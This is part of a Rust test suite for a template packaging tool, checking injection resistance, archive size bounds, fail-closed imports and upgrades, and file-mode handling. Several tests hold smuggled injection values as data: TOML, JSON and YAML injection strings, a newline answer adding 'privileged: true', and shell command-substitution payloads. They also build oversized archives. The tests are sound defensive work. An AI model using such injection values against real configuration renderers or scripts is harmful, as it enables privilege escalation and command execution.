        ans_ok.insert("ratio".into(), ".75".into());
        ans_ok.insert("enabled".into(), "false".into());
        // Literal backslash-n must round trip; IMP-11 rejects actual line breaks before rendering.
        let title = r#"Inject "quote"\n[evil]\nadmin = true"#;
        ans_ok.insert("title".into(), title.into());
        ans_ok.insert("env".into(), "prod".into());

        import_template_with_wizard(
            &pkg_ok_v1,
            &dest_ok,
            "Typed App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans_ok,
                ..Default::default()
            },
        )
        .unwrap();

        let parsed_toml: wpmmcc_env_providers::toml::Value = wpmmcc_env_providers::toml::from_str(
            &fs::read_to_string(dest_ok.join("deploy/settings.toml")).unwrap(),
        )
        .expect("rendered deploy/settings.toml must parse as valid TOML");
        assert_eq!(parsed_toml["replicas"].as_integer(), Some(4));
        assert_eq!(parsed_toml["ratio"].as_float(), Some(0.75));
        assert_eq!(parsed_toml["enabled"].as_bool(), Some(false));
        assert_eq!(
            parsed_toml["title"].as_str(),
            Some(title)
        );
        assert!(
            parsed_toml.get("evil").is_none(),
            "TOML injection must not create [evil] table"
        );
        assert_eq!(parsed_toml["env"].as_str(), Some("prod"));
        assert_eq!(parsed_toml["quoted_num"].as_str(), Some("4"));

        let parsed_json: serde_json::Value = serde_json::from_str(
            &fs::read_to_string(dest_ok.join("deploy/settings.json")).unwrap(),
        )
        .expect("rendered deploy/settings.json must parse as valid JSON");
        assert_eq!(parsed_json["replicas"].as_i64(), Some(4));
        assert_eq!(parsed_json["ratio"].as_f64(), Some(0.75));
        assert_eq!(parsed_json["enabled"].as_bool(), Some(false));
        assert_eq!(
            parsed_json["title"].as_str(),
            Some(title)
        );
        assert_eq!(parsed_json["env"].as_str(), Some("prod"));
        assert_eq!(parsed_json["quoted_num"].as_str(), Some("4"));

        // 2. Non-recipe invalid TOML & JSON fail closed BEFORE any disk write on import
        let author_untyped = g.0.join("author-untyped");
        fs::create_dir_all(author_untyped.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_untyped.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_untyped.join("AGENTS.md"), b"# AGENTS\n").unwrap();
        atomic_write_bytes(&author_untyped.join("deploy/settings.toml"), b"n = {{n}}\n").unwrap();
        atomic_write_bytes(&author_untyped.join("deploy/settings.json"), b"{\"n\": {{n}}}\n")
            .unwrap();
        let pkg_untyped = g.0.join("untyped.tplpkg");
        pack_template_with_options(
            &author_untyped,
            &pkg_untyped,
            "r07-untyped",
            "R07 Untyped",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();

        for bad_val in ["not-a-number", "1, \"evil\": true"] {
            let dest_fail = g.0.join(format!("dest-fail-{}", Uuid::new_v4().simple()));
            let mut bad_ans = BTreeMap::new();
            bad_ans.insert("n".into(), bad_val.into());
            let err = import_template_with_wizard(
                &pkg_untyped,
                &dest_fail,
                "Bad Import",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: bad_ans,
                    ..Default::default()
                },
            )
            .unwrap_err();
            assert!(matches!(err, PmError::InvalidParam(_)), "err={err:?}");
            assert!(
                !dest_fail.exists(),
                "invalid non-recipe JSON/TOML must produce zero disk writes on import"
            );
        }

        // Unresolved bare placeholder on import also fails with zero disk writes
        let dest_unresolved = g.0.join("dest-unresolved");
        let err_unres = import_template(&pkg_untyped, &dest_unresolved, "Unresolved").unwrap_err();
        assert!(matches!(err_unres, PmError::InvalidParam(_)));
        assert!(!dest_unresolved.exists());

        // Overwrite import failure leaves existing directory untouched and creates NO checkpoint
        let dest_overwrite = g.0.join("dest-overwrite-existing");
        fs::create_dir_all(&dest_overwrite).unwrap();
        atomic_write_bytes(&dest_overwrite.join("keep.txt"), b"keep-original\n").unwrap();
        let err_ov = import_template_with_wizard(
            &pkg_untyped,
            &dest_overwrite,
            "Bad Overwrite",
            &[],
            &TemplateImportOptions {
                overwrite: true,
                require_signature: false,
                wizard_answers: BTreeMap::new(),
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(matches!(err_ov, PmError::InvalidParam(_)));
        assert_eq!(
            fs::read_to_string(dest_overwrite.join("keep.txt")).unwrap(),
            "keep-original\n"
        );
        assert!(!dest_overwrite.join("AGENTS.md").exists());
        assert!(checkpoint::list_checkpoints(&dest_overwrite).is_empty());

        // 3. Upgrade with invalid rendered non-recipe TOML/JSON fails BEFORE creating checkpoint or writing ANY file
        let author_bad_v2 = g.0.join("author-bad-v2");
        fs::create_dir_all(author_bad_v2.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_bad_v2.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_bad_v2.join("AGENTS.md"), b"# V2 SHOULD NOT WRITE\n").unwrap();
        atomic_write_bytes(
            &author_bad_v2.join("deploy/settings.toml"),
            b"replicas = {{missing_key}}\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_bad_v2.join("deploy/settings.json"),
            b"{\"replicas\": {{replicas}}}\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_bad_v2.join("wizard.schema.json"),
            fs::read(author_ok.join("wizard.schema.json")).unwrap().as_slice(),
        )
        .unwrap();
        let pkg_bad_v2 = g.0.join("bad-v2.tplpkg");
        pack_template_with_options(
            &author_bad_v2,
            &pkg_bad_v2,
            "r07-typed",
            "R07 Typed",
            "2.0.0",
            "v2-broken-toml",
            None,
            &pack_opts,
        )
        .unwrap();

        let cp_before = checkpoint::list_checkpoints(&dest_ok).len();
        let toml_before = fs::read_to_string(dest_ok.join("deploy/settings.toml")).unwrap();
        let lock_before = fs::read_to_string(dest_ok.join(TEMPLATE_LOCK_FILE)).unwrap();

        let upg_err = upgrade_template(&dest_ok, &pkg_bad_v2).unwrap_err();
        assert!(matches!(upg_err, PmError::InvalidParam(_)), "upg_err={upg_err:?}");
        assert_eq!(
            checkpoint::list_checkpoints(&dest_ok).len(),
            cp_before,
            "failed upgrade must not create a checkpoint"
        );
        assert_eq!(
            fs::read_to_string(dest_ok.join("deploy/settings.toml")).unwrap(),
            toml_before
        );
        assert_eq!(
            fs::read_to_string(dest_ok.join(TEMPLATE_LOCK_FILE)).unwrap(),
            lock_before
        );
        assert!(!dest_ok.join("AGENTS.md.template-new").exists());

        // Broken non-managed JSON file in v2 archive ALSO fails upgrade before checkpoint/writes
        atomic_write_bytes(
            &author_bad_v2.join("deploy/settings.toml"),
            b"replicas = {{replicas}}\n",
        )
        .unwrap();
        fs::create_dir_all(author_bad_v2.join("config")).unwrap();
        atomic_write_bytes(
            &author_bad_v2.join("config/broken.json"),
            b"{\"broken\": [1, 2}\n",
        )
        .unwrap();
        let pkg_bad_json_v2 = g.0.join("bad-json-v2.tplpkg");
        pack_template_with_options(
            &author_bad_v2,
            &pkg_bad_json_v2,
            "r07-typed",
            "R07 Typed",
            "2.0.1",
            "v2-broken-json",
            None,
            &pack_opts,
        )
        .unwrap();
        let upg_json_err = upgrade_template(&dest_ok, &pkg_bad_json_v2).unwrap_err();
        assert!(
            matches!(upg_json_err, PmError::InvalidParam(_)),
            "upg_json_err={upg_json_err:?}"
        );
        assert_eq!(checkpoint::list_checkpoints(&dest_ok).len(), cp_before);
        assert_eq!(
            fs::read_to_string(dest_ok.join(TEMPLATE_LOCK_FILE)).unwrap(),
            lock_before
        );
    }

    #[test]
    fn section6_template_archive_single_entry_and_total_uncompressed_bounds_fail_closed_before_disk_writes()
    {
        let g = Guard::new("sec6-bounds");

        // Prepare a valid imported project first so we can also test `upgrade_template` zero-write fail-closed
        let valid_src = g.0.join("valid-src");
        fs::create_dir_all(&valid_src).unwrap();
        seed_minimal_workspace(&valid_src);
        let valid_pkg = g.0.join("valid-v1.tplpkg");
        pack_template(&valid_src, &valid_pkg, "bounds-tpl", "Bounds", "1.0.0", "v1").unwrap();
        let live_proj = g.0.join("live-proj");
        import_template(&valid_pkg, &live_proj, "Bounds App").unwrap();
        let cp_before = checkpoint::list_checkpoints(&live_proj).len();
        let agents_before = fs::read_to_string(live_proj.join("AGENTS.md")).unwrap();

        let make_manifest_bytes = |ver: &str| {
            let m = TemplateManifest {
                schema_version: "1.0".into(),
                template_id: "bounds-tpl".into(),
                name: "Bounds".into(),
                version: ver.into(),
                profile: ProjectProfile::Web,
                primary_category: None,
                category: None,
                description: "bounds test".into(),
                author: "tester".into(),
                managed_paths: default_managed_paths(),
                created_at: Utc::now().to_rfc3339(),
                content_blake3: None,
                signer_public_key_b64: None,
                signature_b64: None,
                migrations: None,
                extra_unknown_fields: BTreeMap::new(),
            };
            serde_json::to_vec_pretty(&m).unwrap()
        };

        let write_repeat_entry = |builder: &mut tar::Builder<zstd::stream::Encoder<'_, File>>,
                                  path: &str,
                                  byte: u8,
                                  len: u64| {
            let mut header = tar::Header::new_gnu();
            header.set_size(len);
            header.set_mode(0o644);
            header.set_cksum();
            builder
                .append_data(&mut header, path, std::io::repeat(byte).take(len))
                .unwrap();
        };

        // 1. Single-entry uncompressed bound: 16 MiB + 1 byte fails closed with zero disk writes
        let single_oversize_pkg = g.0.join("single-oversize.tplpkg");
        {
            let f = File::create(&single_oversize_pkg).unwrap();
            let enc = zstd::stream::Encoder::new(f, 1).unwrap();
            let mut builder = tar::Builder::new(enc);
            append_in_memory_file(
                &mut builder,
                "template.json",
                &make_manifest_bytes("2.0.0"),
                0o644,
            )
            .unwrap();
            append_in_memory_file(
                &mut builder,
                "scaffold/AGENTS.md",
                b"# SHOULD NEVER BE WRITTEN\n",
                0o644,
            )
            .unwrap();
            write_repeat_entry(
                &mut builder,
                "scaffold/huge.bin",
                b'A',
                DEFAULT_MAX_TPLPKG_ENTRY_BYTES + 1,
            );
            builder.into_inner().unwrap().finish().unwrap();
        }

        let err_prev_single = preview_template(&single_oversize_pkg).unwrap_err();
        assert!(
            matches!(&err_prev_single, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_ENTRY_TOO_LARGE")),
            "expected TEMPLATE_ENTRY_TOO_LARGE, got: {err_prev_single:?}"
        );
        let dest_single = g.0.join("dest-single-oversize");
        let err_imp_single = import_template(&single_oversize_pkg, &dest_single, "Fail").unwrap_err();
        assert!(
            matches!(&err_imp_single, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_ENTRY_TOO_LARGE")),
            "err_imp_single={err_imp_single:?}"
        );
        assert!(
            !dest_single.exists(),
            "single-entry oversize archive MUST fail before creating destination directory"
        );
        let err_upg_single = upgrade_template(&live_proj, &single_oversize_pkg).unwrap_err();
        assert!(
            matches!(&err_upg_single, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_ENTRY_TOO_LARGE")),
            "err_upg_single={err_upg_single:?}"
        );
        assert_eq!(checkpoint::list_checkpoints(&live_proj).len(), cp_before);
        assert_eq!(
            fs::read_to_string(live_proj.join("AGENTS.md")).unwrap(),
            agents_before
        );

        // 2. Total uncompressed bound: 9 x 15 MiB (= 135 MiB > 128 MiB, each entry <= 16 MiB)
        // fails closed with zero disk writes on preview, import, and upgrade
        let total_oversize_pkg = g.0.join("total-oversize.tplpkg");
        {
            let f = File::create(&total_oversize_pkg).unwrap();
            let enc = zstd::stream::Encoder::new(f, 1).unwrap();
            let mut builder = tar::Builder::new(enc);
            append_in_memory_file(
                &mut builder,
                "template.json",
                &make_manifest_bytes("2.0.0"),
                0o644,
            )
            .unwrap();
            append_in_memory_file(
                &mut builder,
                "scaffold/AGENTS.md",
                b"# SHOULD NEVER BE WRITTEN\n",
                0o644,
            )
            .unwrap();
            let chunk_size: u64 = 15 * 1024 * 1024;
            assert!(chunk_size <= DEFAULT_MAX_TPLPKG_ENTRY_BYTES);
            for idx in 0..9 {
                write_repeat_entry(
                    &mut builder,
                    &format!("scaffold/part-{idx}.bin"),
                    b'B',
                    chunk_size,
                );
            }
            builder.into_inner().unwrap().finish().unwrap();
        }

        let err_prev_total = preview_template(&total_oversize_pkg).unwrap_err();
        assert!(
            matches!(&err_prev_total, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_UNCOMPRESSED_TOO_LARGE")),
            "expected TEMPLATE_UNCOMPRESSED_TOO_LARGE, got: {err_prev_total:?}"
        );
        let dest_total = g.0.join("dest-total-oversize");
        let err_imp_total = import_template(&total_oversize_pkg, &dest_total, "Fail").unwrap_err();
        assert!(
            matches!(&err_imp_total, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_UNCOMPRESSED_TOO_LARGE")),
            "err_imp_total={err_imp_total:?}"
        );
        assert!(
            !dest_total.exists(),
            "total-uncompressed oversize archive MUST fail before creating destination directory"
        );
        let err_upg_total = upgrade_template(&live_proj, &total_oversize_pkg).unwrap_err();
        assert!(
            matches!(&err_upg_total, PmError::ArchiveError(msg) if msg.contains("TEMPLATE_UNCOMPRESSED_TOO_LARGE")),
            "err_upg_total={err_upg_total:?}"
        );
        assert_eq!(checkpoint::list_checkpoints(&live_proj).len(), cp_before);
        assert_eq!(
            fs::read_to_string(live_proj.join("AGENTS.md")).unwrap(),
            agents_before
        );

        // 3. Exact off-by-one boundary checks with custom `TemplateArchiveBounds`
        let manifest_bytes = make_manifest_bytes("1.0.0");
        let payload_a = vec![b'x'; 2048];
        let payload_b = vec![b'y'; 2048];
        let exact_total = (manifest_bytes.len() + payload_a.len() + payload_b.len()) as u64;

        let mut tar_buf = Vec::new();
        {
            let mut builder = tar::Builder::new(&mut tar_buf);
            append_in_memory_file(&mut builder, "template.json", &manifest_bytes, 0o644).unwrap();
            append_in_memory_file(&mut builder, "scaffold/a.txt", &payload_a, 0o644).unwrap();
            append_in_memory_file(&mut builder, "scaffold/b.txt", &payload_b, 0o644).unwrap();
            builder.finish().unwrap();
        }
        let zst_bytes = zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap();

        let exact_bounds = TemplateArchiveBounds {
            max_archive_bytes: zst_bytes.len() as u64,
            max_entry_bytes: 2048.max(manifest_bytes.len() as u64),
            max_total_uncompressed_bytes: exact_total,
            max_entries: 3,
        };
        assert!(inspect_archive_bytes_with_bounds(&zst_bytes, exact_bounds).is_ok());

        // Single-entry limit - 1 fails closed
        let tight_entry = TemplateArchiveBounds {
            max_entry_bytes: exact_bounds.max_entry_bytes - 1,
            ..exact_bounds
        };
        assert!(matches!(
            inspect_archive_bytes_with_bounds(&zst_bytes, tight_entry),
            Err(PmError::ArchiveError(msg)) if msg.contains("TEMPLATE_ENTRY_TOO_LARGE")
        ));

        // Total uncompressed limit - 1 fails closed
        let tight_total = TemplateArchiveBounds {
            max_total_uncompressed_bytes: exact_total - 1,
            ..exact_bounds
        };
        assert!(matches!(
            inspect_archive_bytes_with_bounds(&zst_bytes, tight_total),
            Err(PmError::ArchiveError(msg)) if msg.contains("TEMPLATE_UNCOMPRESSED_TOO_LARGE")
        ));

        // Compressed archive limit - 1 fails closed
        let tight_compressed = TemplateArchiveBounds {
            max_archive_bytes: (zst_bytes.len() as u64) - 1,
            ..exact_bounds
        };
        assert!(matches!(
            inspect_archive_bytes_with_bounds(&zst_bytes, tight_compressed),
            Err(PmError::ArchiveError(msg)) if msg.contains("TEMPLATE_ARCHIVE_TOO_LARGE")
        ));

        // Entry count limit - 1 fails closed
        let tight_entries = TemplateArchiveBounds {
            max_entries: 2,
            ..exact_bounds
        };
        assert!(matches!(
            inspect_archive_bytes_with_bounds(&zst_bytes, tight_entries),
            Err(PmError::ArchiveError(msg)) if msg.contains("TEMPLATE_ARCHIVE_TOO_MANY_ENTRIES")
        ));
    }

    #[test]
    fn comp02_pack_preserves_executable_bit_and_import_restores_0755() {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let g = Guard::new("comp02-modes");
            let src = g.0.join("src");
            fs::create_dir_all(src.join("scripts")).unwrap();
            atomic_write_bytes(
                &src.join("workspace.toml"),
                b"schema_version = \"1.0\"\nprofile = \"web\"\n",
            )
            .unwrap();
            atomic_write_bytes(&src.join("AGENTS.md"), b"# {{project_name}}\n").unwrap();
            atomic_write_bytes(&src.join("scripts/setup.sh"), b"#!/bin/sh\necho hi\n").unwrap();
            fs::set_permissions(
                src.join("scripts/setup.sh"),
                fs::Permissions::from_mode(0o755),
            )
            .unwrap();
            // setuid bit must be stripped to plain 0755
            fs::set_permissions(
                src.join("AGENTS.md"),
                fs::Permissions::from_mode(0o4644),
            )
            .unwrap();

            let pkg = g.0.join("comp02.tplpkg");
            pack_template(&src, &pkg, "comp02-tpl", "COMP02", "1.0.0", "modes").unwrap();

            let dest = g.0.join("dest");
            import_template(&pkg, &dest, "ModeApp").unwrap();
            assert_eq!(
                fs::symlink_metadata(dest.join("scripts/setup.sh"))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o755,
                "executable script must import as 0755"
            );
            assert_eq!(
                fs::symlink_metadata(dest.join("AGENTS.md"))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o644,
                "setuid must be cleared; non-exec stays 0644"
            );
        }
    }

    #[test]
    fn imp11_yaml_answers_remain_single_scalars_in_block_and_flow_collections() {
        let value = "a: b, other: true # \"quoted\" 'single' \\ {{project_slug}}";
        let answers = BTreeMap::from([("a".into(), value.into())]);
        let src = b"# keep this comment\nplain: {{a}}\nquoted: ['x {{a}}', \"{{a}}!\"]\nflow: {name: {{a}}, flag: false}\nlabel: {{project_name}}\nblock: |\n  Hello {{a}}\nend: ok\n";
        for path in ["config.yaml", "config.YML"] {
            let bytes = render_template_file_bytes(path, src, "true", "app", &[], &answers).unwrap();
            assert!(bytes.starts_with(b"# keep this comment\n"));
            let yaml: serde_yaml::Value = serde_yaml::from_slice(&bytes).unwrap();
            assert_eq!(yaml.as_mapping().unwrap().len(), 6);
            assert_eq!(yaml["plain"].as_str(), Some(value));
            assert_eq!(yaml["quoted"][0], format!("x {value}"));
            assert_eq!(yaml["quoted"][1], format!("{value}!"));
            assert_eq!(yaml["flow"]["name"], value);
            assert_eq!(yaml["flow"].as_mapping().unwrap().len(), 2);
            assert_eq!(yaml["label"].as_str(), Some("true"));
            assert_eq!(yaml["block"], format!("Hello {value}\n"));
        }
    }

    #[test]
    fn imp11_shell_metacharacters_round_trip_as_one_argument_in_each_quote_context() {
        let value = "a ' \" ; # | & `printf x` $(printf y) $HOME \\ {{project_slug}}";
        let bytes = render_template_file_bytes("scripts/test.sh",
            b"printf '%s\\n' pre{{project_name}}post '{{project_name}}' \"{{project_name}}\"\n",
            value, "app", &[], &BTreeMap::new()).unwrap();
        let source = String::from_utf8(bytes).unwrap();
        let args = shlex::split(&source).unwrap();
        assert_eq!(args[2..], [format!("pre{value}post"), value.into(), value.into()]);
        #[cfg(unix)]
        {
            let result = std::process::Command::new("/bin/sh").args(["-c", &source]).output().unwrap();
            assert!(result.status.success());
            assert_eq!(String::from_utf8(result.stdout).unwrap(), format!("pre{value}post\n{value}\n{value}\n"));
        }
        assert!(render_template_file_bytes("test.sh", b"cat <<EOF\n{{project_name}}\nEOF\n",
            value, "app", &[], &BTreeMap::new()).is_err());
        assert!(render_template_file_bytes("test.sh", b"sh -c 'printf %s {{project_name}}'\n",
            value, "app", &[], &BTreeMap::new()).is_err());
        let hook = render_template_file_bytes("scripts/setup", b"#!/usr/bin/env bash\nprintf %s {{project_name}}\n",
            value, "app", &[], &BTreeMap::new()).unwrap();
        assert_eq!(shlex::split(std::str::from_utf8(&hook).unwrap()).unwrap()[2], value);
    }

    #[test]
    fn imp11_compose_command_preserves_argv_and_quotes_explicit_shell_script() {
        let value = "a: # '$HOME' \" $(printf x);";
        for cmd in [
            "sh -c 'printf %s {{a}}'",
            "[/bin/sh, -ec, 'printf %s {{a}}']",
            "\n      - /bin/sh\n      - -c\n      - |\n        printf %s {{a}}",
        ] {
            let raw = format!("services:\n  web:\n    command: {cmd}\n    environment:\n      NOTE: {{{{a}}}}\n");
            let answers = BTreeMap::from([("a".into(), value.into())]);
            let bytes = render_template_file_bytes("deploy/compose.yaml", raw.as_bytes(),
                "Project", "project", &[], &answers).unwrap();
            let yaml: serde_yaml::Value = serde_yaml::from_slice(&bytes).unwrap();
            assert_eq!(yaml["services"]["web"]["environment"]["NOTE"], value.replace('$', "$$"));
            let script = yaml["services"]["web"]["command"][2].as_str().unwrap().replace("$$", "$");
            assert_eq!(shlex::split(&script).unwrap(), ["printf", "%s", value]);
        }
        let bytes = render_template_file_bytes("compose.yml", b"services: {app: {command: 'echo {{project_name}}'}}",
            value, "app", &[], &BTreeMap::new()).unwrap();
        let yaml: serde_yaml::Value = serde_yaml::from_slice(&bytes).unwrap();
        assert_eq!(yaml["services"]["app"]["command"][1], value.replace('$', "$$"));
        let bytes = render_template_file_bytes(
            "compose.yml", b"services:\n  web:\n    entrypoint: [bash, -o, pipefail, -c, --]\n    command: ['printf %s {{project_name}}']\n",
            value, "app", &[], &BTreeMap::new()).unwrap();
        let yaml: serde_yaml::Value = serde_yaml::from_slice(&bytes).unwrap();
        let script = yaml["services"]["web"]["command"][0].as_str().unwrap().replace("$$", "$");
        assert_eq!(shlex::split(&script).unwrap(), ["printf", "%s", value]);
        let bytes = render_template_file_bytes(
            "compose.yml", b"services:\n  web:\n    healthcheck:\n      test: [CMD-SHELL, 'printf %s {{project_name}}']\n",
            value, "app", &[], &BTreeMap::new()).unwrap();
        let yaml: serde_yaml::Value = serde_yaml::from_slice(&bytes).unwrap();
        let script = yaml["services"]["web"]["healthcheck"]["test"][1].as_str().unwrap().replace("$$", "$");
        assert_eq!(shlex::split(&script).unwrap(), ["printf", "%s", value]);
    }

    #[test]
    fn imp11_single_pass_placeholder_no_recursive_expansion_and_rejects_newline_answers() {
        // Recursive expansion must not occur: answer for `a` containing `{{b}}` stays literal.
        let raw = b"X={{a}} Y={{b}} Z={{project_name}}";
        let mut answers = BTreeMap::new();
        answers.insert("a".into(), "outer-{{b}}-tail".into());
        answers.insert("b".into(), "INNER".into());
        let out = String::from_utf8(render_placeholders_with_answers(
            raw,
            "Demo",
            "demo",
            &answers,
        ))
        .unwrap();
        assert_eq!(out, "X=outer-{{b}}-tail Y=INNER Z=Demo");

        let fields = vec![TemplateWizardField {
            key: "payload".into(),
            title: "Payload".into(),
            field_type: "string".into(),
            required: true,
            default_value: None,
            options: vec![],
            pattern: None,
            min_length: None,
            max_length: None,
            minimum: None,
            maximum: None,
            visible_when: None,
        }];
        let mut bad = BTreeMap::new();
        bad.insert("payload".into(), "line1\nprivileged: true".into());
        let err = resolve_and_validate_wizard_answers(&fields, &bad, "App", "app")
            .expect_err("newline answers must be rejected");
        assert!(
            matches!(err, PmError::InvalidParam(ref m) if m.contains("换行") || m.contains("控制")),
            "got {err}"
        );
    }

    #[test]
    fn a11_staged_import_leaves_zero_staging_remnants_and_upgrade_preserves_posix_modes() {
        let g = Guard::new("a11-stage-modes");
        let author_v1 = g.0.join("author_v1");
        fs::create_dir_all(author_v1.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_v1.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_v1.join("AGENTS.md"), b"# AGENTS v1\n").unwrap();
        atomic_write_bytes(&author_v1.join("deploy/old.cfg"), b"v=1\n").unwrap();

        let pkg_v1 = g.0.join("a11-v1.tplpkg");
        pack_template_with_options(
            &author_v1,
            &pkg_v1,
            "a11-tpl",
            "A11 Tpl",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: true,
                migrations: None,
                ..Default::default()
            },
        )
        .unwrap();

        let dest = g.0.join("app_dest");
        import_template(&pkg_v1, &dest, "A11 App").unwrap();

        // Verify zero leftover `.wpmmcc-import-stage-*` sibling directories
        let leftovers: Vec<_> = fs::read_dir(&g.0)
            .unwrap()
            .filter_map(Result::ok)
            .filter(|e| {
                e.file_name()
                    .to_string_lossy()
                    .starts_with(".wpmmcc-import-stage-")
            })
            .collect();
        assert!(leftovers.is_empty(), "leftover staging dirs: {leftovers:?}");

        // Set custom POSIX modes (0755 on deploy/old.cfg and 0600 on AGENTS.md) before v2 upgrade + rename
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            fs::set_permissions(dest.join("AGENTS.md"), fs::Permissions::from_mode(0o600)).unwrap();
            fs::set_permissions(
                dest.join("deploy/old.cfg"),
                fs::Permissions::from_mode(0o755),
            )
            .unwrap();
        }

        let author_v2 = g.0.join("author_v2");
        fs::create_dir_all(author_v2.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_v2.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_v2.join("AGENTS.md"), b"# AGENTS v2\n").unwrap();
        atomic_write_bytes(&author_v2.join("deploy/new.cfg"), b"v=2\n").unwrap();

        let pkg_v2 = g.0.join("a11-v2.tplpkg");
        pack_template_with_options(
            &author_v2,
            &pkg_v2,
            "a11-tpl",
            "A11 Tpl",
            "2.0.0",
            "v2",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: true,
                migrations: Some(TemplateMigrations {
                    renames: vec![TemplateRenameRule {
                        from: "deploy/old.cfg".into(),
                        to: "deploy/new.cfg".into(),
                    }],
                }),
                ..Default::default()
            },
        )
        .unwrap();

        let upg = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_renames: vec!["deploy/old.cfg".into()],
                ..Default::default()
            },
        )
        .unwrap();
        assert!(upg.fully_applied);
        assert!(dest.join("deploy/new.cfg").is_file());
        assert!(!dest.join("deploy/old.cfg").exists());

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                fs::symlink_metadata(dest.join("AGENTS.md"))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o600,
                "upgrade overwrite must preserve existing 0600 mode"
            );
            assert_eq!(
                fs::symlink_metadata(dest.join("deploy/new.cfg"))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777,
                0o755,
                "managed rename must copy source 0755 mode onto destination"
            );
        }
    }
}
